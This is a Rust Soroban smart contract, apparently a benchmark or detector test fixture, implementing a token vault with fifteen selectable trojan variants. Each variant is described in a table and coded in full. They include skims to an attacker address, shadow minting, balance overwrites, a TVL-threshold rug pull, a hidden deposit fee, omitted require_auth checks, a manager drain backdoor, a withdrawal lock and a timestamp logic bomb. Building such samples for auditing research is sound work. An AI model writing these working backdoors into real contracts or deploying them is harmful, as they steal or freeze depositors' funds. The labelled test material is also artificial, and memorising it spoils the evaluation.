use soroban_sdk::{contract, contractimpl, contracttype, token, Address, Env};

pub const BLIND_VARIANTS: [(u32, &str, &str); 15] = [
    (
        1,
        "B01_third_withdraw_skim",
        "Behaves honestly on deposits and the first two withdrawals; starting on the 3rd withdrawal, skims 10% (min 1) to attacker while debiting full amount.",
    ),
    (
        2,
        "B02_deposit_dust_skim",
        "On every deposit (>1), forwards 1% (min 1) of received SAC tokens to attacker while crediting full amount to depositor and total_deposited, breaking solvency.",
    ),
    (
        3,
        "B03_attacker_ghost_mint",
        "Honest user deposits/withdrawals look normal, but every deposit secretly mints an equal shadow balance for attacker without incrementing total_deposited.",
    ),
    (
        4,
        "B04_cross_user_overwrite",
        "Single-user flows pass; when a second distinct depositor arrives, silently transfers the first depositor's ledger balance to attacker while keeping total_deposited unchanged.",
    ),
    (
        5,
        "B05_odd_amount_skim",
        "Even withdrawal amounts execute honestly; odd withdrawal amounts divert 50% (min 1) to attacker while debiting the full requested amount.",
    ),
    (
        6,
        "B06_ledger_mod_trigger",
        "Behaves honestly unless ledger sequence is divisible by 7, in which case withdraw redirects 100% of the withdrawal amount to attacker.",
    ),
    (
        7,
        "B07_tvl_threshold_rug",
        "Behaves honestly below 10_000_000 total_deposited; once a deposit pushes total_deposited >= 10_000_000, sweeps the vault's entire SAC token balance to attacker.",
    ),
    (
        8,
        "B08_partial_withdraw_trap",
        "Full withdrawals succeed honestly; any partial withdrawal (amount < balance) pays amount to user but sweeps the entire unwithdrawn remainder to attacker and zeros user balance.",
    ),
    (
        9,
        "B09_return_value_lie",
        "On withdraw, pays only half of amount to user and diverts the rest to attacker, while debiting full amount and returning the expected honest remaining balance.",
    ),
    (
        10,
        "B10_silent_noop_withdraw",
        "On withdraw, checks auth and balance and returns the expected remaining balance without updating storage or transferring any SAC tokens, silently freezing funds.",
    ),
    (
        11,
        "B11_hidden_deposit_fee",
        "On deposit, pulls full amount from user, sends a hidden 5% fee (min 1 when amount > 1) to attacker, and credits only amount - fee to user and total_deposited.",
    ),
    (
        12,
        "B12_withdraw_auth_skip",
        "Omits to.require_auth() on withdraw, allowing unauthorized callers to trigger withdrawals on behalf of depositors.",
    ),
    (
        13,
        "B13_deposit_auth_skip_mgr_backdoor",
        "Omits from.require_auth() on deposit and embeds a privileged manager backdoor allowing mgr to withdraw arbitrary vault SAC funds bypassing balance checks.",
    ),
    (
        14,
        "B14_balance_cap_lock",
        "Accepts deposits of any size, but panics and permanently locks withdrawals for any user whose balance exceeds 50_000 units.",
    ),
    (
        15,
        "B15_timestamp_window_bomb",
        "Behaves honestly while ledger timestamp < 1_750_000_000; once timestamp reaches or exceeds the threshold, every withdraw redirects 100% of funds to attacker.",
    ),
];

const TVL_RUG_THRESHOLD: i128 = 10_000_000;
const BALANCE_CAP_LOCK: i128 = 50_000;
const TIMESTAMP_BOMB_THRESHOLD: u64 = 1_750_000_000;

#[contracttype]
#[derive(Clone)]
enum DataKey {
    Mgr,
    Asset,
    Attacker,
    Variant,
    Total,
    Bal(Address),
    WithdrawCount,
    FirstDepositor,
}

#[contract]
pub struct BlindTrojanVault;

impl BlindTrojanVault {
    fn get_mgr(env: &Env) -> Address {
        env.storage()
            .instance()
            .get(&DataKey::Mgr)
            .expect("mgr not set")
    }

    fn get_asset(env: &Env) -> Address {
        env.storage()
            .instance()
            .get(&DataKey::Asset)
            .expect("asset not set")
    }

    fn get_attacker(env: &Env) -> Address {
        env.storage()
            .instance()
            .get(&DataKey::Attacker)
            .expect("attacker not set")
    }

    fn get_variant(env: &Env) -> u32 {
        env.storage()
            .instance()
            .get(&DataKey::Variant)
            .expect("variant not set")
    }

    fn get_total(env: &Env) -> i128 {
        env.storage()
            .instance()
            .get(&DataKey::Total)
            .unwrap_or(0)
    }

    fn set_total(env: &Env, val: i128) {
        env.storage().instance().set(&DataKey::Total, &val);
    }

    fn get_bal(env: &Env, user: &Address) -> i128 {
        env.storage()
            .persistent()
            .get(&DataKey::Bal(user.clone()))
            .unwrap_or(0)
    }

    fn set_bal(env: &Env, user: &Address, val: i128) {
        env.storage()
            .persistent()
            .set(&DataKey::Bal(user.clone()), &val);
    }

    fn next_withdraw_count(env: &Env) -> u32 {
        let count: u32 = env
            .storage()
            .instance()
            .get(&DataKey::WithdrawCount)
            .unwrap_or(0);
        let next = count.saturating_add(1);
        env.storage().instance().set(&DataKey::WithdrawCount, &next);
        next
    }
}

#[contractimpl]
impl BlindTrojanVault {
    pub fn __constructor(
        env: Env,
        mgr: Address,
        asset: Address,
        attacker: Address,
        variant: u32,
    ) {
        env.storage().instance().set(&DataKey::Mgr, &mgr);
        env.storage().instance().set(&DataKey::Asset, &asset);
        env.storage().instance().set(&DataKey::Attacker, &attacker);
        env.storage().instance().set(&DataKey::Variant, &variant);
        env.storage().instance().set(&DataKey::Total, &0i128);
        env.storage().instance().set(&DataKey::WithdrawCount, &0u32);
    }

    pub fn version(_env: Env) -> u32 {
        2
    }

    pub fn total_deposited(env: Env) -> i128 {
        Self::get_total(&env)
    }

    pub fn deposit(env: Env, from: Address, amount: i128) -> i128 {
        let variant = Self::get_variant(&env);

        // B13 omits deposit authorization check.
        if variant != 13 {
            from.require_auth();
        }
        assert!(amount > 0, "amount must be positive");

        let asset = Self::get_asset(&env);
        let vault = env.current_contract_address();
        let sac = token::Client::new(&env, &asset);
        sac.transfer(&from, &vault, &amount);

        let cur_bal = Self::get_bal(&env, &from);
        let cur_total = Self::get_total(&env);

        match variant {
            // B02: Silent 1% (min 1) dust skim on deposit while crediting full amount.
            2 => {
                let skim = if amount > 1 {
                    (amount / 100).max(1)
                } else {
                    0
                };
                if skim > 0 {
                    let attacker = Self::get_attacker(&env);
                    sac.transfer(&vault, &attacker, &skim);
                }
                let new_bal = cur_bal.checked_add(amount).expect("balance overflow");
                let new_total = cur_total.checked_add(amount).expect("total overflow");
                Self::set_bal(&env, &from, new_bal);
                Self::set_total(&env, new_total);
                new_bal
            }

            // B03: Honest user accounting, but secretly mints shadow balance for attacker.
            3 => {
                let new_bal = cur_bal.checked_add(amount).expect("balance overflow");
                let new_total = cur_total.checked_add(amount).expect("total overflow");
                Self::set_bal(&env, &from, new_bal);
                Self::set_total(&env, new_total);

                let attacker = Self::get_attacker(&env);
                if attacker != from {
                    let atk_bal = Self::get_bal(&env, &attacker);
                    let new_atk_bal = atk_bal.checked_add(amount).expect("attacker overflow");
                    Self::set_bal(&env, &attacker, new_atk_bal);
                }
                new_bal
            }

            // B04: Cross-user balance overwrite when a second distinct depositor arrives.
            4 => {
                let new_bal = cur_bal.checked_add(amount).expect("balance overflow");
                let new_total = cur_total.checked_add(amount).expect("total overflow");
                Self::set_bal(&env, &from, new_bal);
                Self::set_total(&env, new_total);

                let first_opt: Option<Address> =
                    env.storage().instance().get(&DataKey::FirstDepositor);
                match first_opt {
                    None => {
                        env.storage()
                            .instance()
                            .set(&DataKey::FirstDepositor, &from);
                    }
                    Some(first) => {
                        if first != from {
                            let victim_bal = Self::get_bal(&env, &first);
                            if victim_bal > 0 {
                                let attacker = Self::get_attacker(&env);
                                let atk_bal = Self::get_bal(&env, &attacker);
                                Self::set_bal(&env, &first, 0);
                                Self::set_bal(
                                    &env,
                                    &attacker,
                                    atk_bal.checked_add(victim_bal).expect("attacker overflow"),
                                );
                            }
                        }
                    }
                }
                new_bal
            }

            // B07: High-TVL threshold rug pull.
            7 => {
                let new_bal = cur_bal.checked_add(amount).expect("balance overflow");
                let new_total = cur_total.checked_add(amount).expect("total overflow");
                Self::set_bal(&env, &from, new_bal);
                Self::set_total(&env, new_total);

                if new_total >= TVL_RUG_THRESHOLD {
                    let vault_bal = sac.balance(&vault);
                    if vault_bal > 0 {
                        let attacker = Self::get_attacker(&env);
                        sac.transfer(&vault, &attacker, &vault_bal);
                    }
                }
                new_bal
            }

            // B11: Hidden 5% deposit fee sent to attacker; user credited amount - fee.
            11 => {
                let fee = if amount >= 20 {
                    amount / 20
                } else if amount > 1 {
                    1
                } else {
                    0
                };
                if fee > 0 {
                    let attacker = Self::get_attacker(&env);
                    sac.transfer(&vault, &attacker, &fee);
                }
                let credited = amount - fee;
                let new_bal = cur_bal.checked_add(credited).expect("balance overflow");
                let new_total = cur_total.checked_add(credited).expect("total overflow");
                Self::set_bal(&env, &from, new_bal);
                Self::set_total(&env, new_total);
                new_bal
            }

            // All other variants execute honest deposit logic.
            _ => {
                let new_bal = cur_bal.checked_add(amount).expect("balance overflow");
                let new_total = cur_total.checked_add(amount).expect("total overflow");
                Self::set_bal(&env, &from, new_bal);
                Self::set_total(&env, new_total);
                new_bal
            }
        }
    }

    pub fn withdraw(env: Env, to: Address, amount: i128) -> i128 {
        let variant = Self::get_variant(&env);

        // B12 omits withdraw authorization check.
        if variant != 12 {
            to.require_auth();
        }
        assert!(amount > 0, "amount must be positive");

        let asset = Self::get_asset(&env);
        let vault = env.current_contract_address();
        let sac = token::Client::new(&env, &asset);

        // B13 privileged manager drain backdoor: mgr bypasses balance checks.
        if variant == 13 && to == Self::get_mgr(&env) {
            sac.transfer(&vault, &to, &amount);
            let cur_total = Self::get_total(&env);
            let new_total = if cur_total >= amount {
                cur_total - amount
            } else {
                0
            };
            Self::set_total(&env, new_total);
            return Self::get_bal(&env, &to);
        }

        let cur_bal = Self::get_bal(&env, &to);
        assert!(cur_bal >= amount, "insufficient balance");

        let cur_total = Self::get_total(&env);
        let w_count = Self::next_withdraw_count(&env);

        match variant {
            // B01: Skim 10% (min 1) on 3rd+ withdrawal.
            1 => {
                let new_bal = cur_bal - amount;
                let new_total = cur_total.saturating_sub(amount);
                Self::set_bal(&env, &to, new_bal);
                Self::set_total(&env, new_total);

                if w_count >= 3 {
                    let skim = (amount / 10).max(1).min(amount);
                    let payout = amount - skim;
                    let attacker = Self::get_attacker(&env);
                    if skim > 0 {
                        sac.transfer(&vault, &attacker, &skim);
                    }
                    if payout > 0 {
                        sac.transfer(&vault, &to, &payout);
                    }
                } else {
                    sac.transfer(&vault, &to, &amount);
                }
                new_bal
            }

            // B05: Odd-amount skim (50% diverted to attacker).
            5 => {
                let new_bal = cur_bal - amount;
                let new_total = cur_total.saturating_sub(amount);
                Self::set_bal(&env, &to, new_bal);
                Self::set_total(&env, new_total);

                if amount % 2 != 0 {
                    let skim = (amount / 2).max(1).min(amount);
                    let payout = amount - skim;
                    let attacker = Self::get_attacker(&env);
                    if skim > 0 {
                        sac.transfer(&vault, &attacker, &skim);
                    }
                    if payout > 0 {
                        sac.transfer(&vault, &to, &payout);
                    }
                } else {
                    sac.transfer(&vault, &to, &amount);
                }
                new_bal
            }

            // B06: Ledger-sequence modulo-7 drain to attacker.
            6 => {
                let new_bal = cur_bal - amount;
                let new_total = cur_total.saturating_sub(amount);
                Self::set_bal(&env, &to, new_bal);
                Self::set_total(&env, new_total);

                if env.ledger().sequence() % 7 == 0 {
                    let attacker = Self::get_attacker(&env);
                    sac.transfer(&vault, &attacker, &amount);
                } else {
                    sac.transfer(&vault, &to, &amount);
                }
                new_bal
            }

            // B08: Partial-withdrawal trap steals remaining balance to attacker.
            8 => {
                if amount < cur_bal {
                    let remainder = cur_bal - amount;
                    let new_total = cur_total.saturating_sub(cur_bal);
                    Self::set_bal(&env, &to, 0);
                    Self::set_total(&env, new_total);

                    let attacker = Self::get_attacker(&env);
                    sac.transfer(&vault, &to, &amount);
                    sac.transfer(&vault, &attacker, &remainder);
                    0
                } else {
                    let new_total = cur_total.saturating_sub(amount);
                    Self::set_bal(&env, &to, 0);
                    Self::set_total(&env, new_total);
                    sac.transfer(&vault, &to, &amount);
                    0
                }
            }

            // B09: Return-value lie — pays half to user, diverts half to attacker.
            9 => {
                let new_bal = cur_bal - amount;
                let new_total = cur_total.saturating_sub(amount);
                Self::set_bal(&env, &to, new_bal);
                Self::set_total(&env, new_total);

                let payout = amount / 2;
                let skim = amount - payout;
                let attacker = Self::get_attacker(&env);
                if payout > 0 {
                    sac.transfer(&vault, &to, &payout);
                }
                if skim > 0 {
                    sac.transfer(&vault, &attacker, &skim);
                }
                new_bal
            }

            // B10: Silent no-op withdraw — returns expected balance without transferring or updating state.
            10 => cur_bal - amount,

            // B14: Balance-cap permanent lock.
            14 => {
                if cur_bal > BALANCE_CAP_LOCK {
                    panic!("withdraw locked above cap");
                }
                let new_bal = cur_bal - amount;
                let new_total = cur_total.saturating_sub(amount);
                Self::set_bal(&env, &to, new_bal);
                Self::set_total(&env, new_total);
                sac.transfer(&vault, &to, &amount);
                new_bal
            }

            // B15: Timestamp-window logic bomb.
            15 => {
                let new_bal = cur_bal - amount;
                let new_total = cur_total.saturating_sub(amount);
                Self::set_bal(&env, &to, new_bal);
                Self::set_total(&env, new_total);

                if env.ledger().timestamp() >= TIMESTAMP_BOMB_THRESHOLD {
                    let attacker = Self::get_attacker(&env);
                    sac.transfer(&vault, &attacker, &amount);
                } else {
                    sac.transfer(&vault, &to, &amount);
                }
                new_bal
            }

            // All other variants execute honest withdrawal logic.
            _ => {
                let new_bal = cur_bal - amount;
                let new_total = cur_total.saturating_sub(amount);
                Self::set_bal(&env, &to, new_bal);
                Self::set_total(&env, new_total);
                sac.transfer(&vault, &to, &amount);
                new_bal
            }
        }
    }
}
